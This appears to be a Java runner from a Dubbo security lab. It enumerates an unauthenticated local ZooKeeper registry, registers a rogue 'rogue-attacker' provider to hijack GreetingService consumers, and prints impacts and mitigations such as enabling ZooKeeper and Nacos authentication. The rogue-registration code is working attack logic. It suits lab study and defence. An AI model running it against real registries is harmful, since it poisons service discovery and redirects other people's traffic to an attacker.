package org.dubbo.sec.lab.registry.test;

import org.dubbo.sec.lab.common.registry.ZKHelper;
import java.util.List;

/**
 * Orchestrates the full registry security scenario:
 * 1. Probe ZK (no auth) -> enumerate services
 * 2. Register rogue provider in ZK
 * 3. Probe Nacos (no auth) -> enumerate instances
 * 4. Summary of registry security issues
 * EDUCATIONAL PURPOSES ONLY.
 */
public class RegistrySecurityScenarioRunner {
    public static void main(String[] args) throws Exception {
        String zkAddr = "localhost:2181";
        String nacosAddr = "localhost:8848";

        System.out.println("=============================================");
        System.out.println("  REGISTRY SECURITY SCENARIO");
        System.out.println("  Dubbo + ZooKeeper/Nacos Unauthorized Access");
        System.out.println("=============================================\n");

        // Phase 1: ZK Enumeration
        System.out.println("--- Phase 1: ZooKeeper Unauthorized Enumeration ---");
        ZKHelper zk = new ZKHelper(zkAddr);
        zk.connect();
        List<String> services = zk.listServices();
        System.out.println("[+] Services discovered: " + services);
        for (String svc : services) {
            if (!svc.equals("config") && !svc.equals("metadata")) {
                zk.dumpServiceTree(svc);
            }
        }

        // Phase 2: Rogue Registration
        System.out.println("\n--- Phase 2: Rogue Provider Registration ---");
        String rogueUrl = "dubbo://10.0.0.99:9999/"
            + "org.dubbo.sec.lab.common.api.GreetingService"
            + "?application=rogue-attacker"
            + "&dubbo=2.7.8"
            + "&interface=org.dubbo.sec.lab.common.api.GreetingService"
            + "&methods=sayHello"
            + "&side=provider"
            + "&timestamp=" + System.currentTimeMillis();

        try {
            zk.registerProvider("org.dubbo.sec.lab.common.api.GreetingService", rogueUrl);
            System.out.println("[+] Rogue provider registered! Consumer traffic can be hijacked.");
        } catch (Exception e) {
            System.out.println("[*] Registration attempt result: " + e.getMessage());
        }

        zk.close();

        // Phase 3: Summary
        System.out.println("\n--- Registry Security Summary ---");
        System.out.println("1. ZooKeeper: NO authentication required");
        System.out.println("   - Anyone can list /dubbo/* and see all services");
        System.out.println("   - Anyone can register/deregister providers");
        System.out.println("   - Anyone can write route rules and configurators");
        System.out.println();
        System.out.println("2. Nacos: Authentication DISABLED by default");
        System.out.println("   - HTTP API is fully open (list/create/delete)");
        System.out.println("   - Anyone can register instances");
        System.out.println();
        System.out.println("3. Impact:");
        System.out.println("   - Service discovery poisoning: redirect consumers to attacker");
        System.out.println("   - Rogue provider: serve malicious responses or exploit consumers");
        System.out.println("   - Route injection: redirect traffic flows");
        System.out.println();
        System.out.println("4. Mitigations:");
        System.out.println("   - Enable ZooKeeper SASL/Digest authentication");
        System.out.println("   - Enable Nacos auth: nacos.core.auth.enabled=true");
        System.out.println("   - Use network-level ACLs to restrict ZK/Nacos access");
        System.out.println("   - Enable Dubbo authentication tokens");
        System.out.println("   - Enable Dubbo TLS for transport security");
    }
}
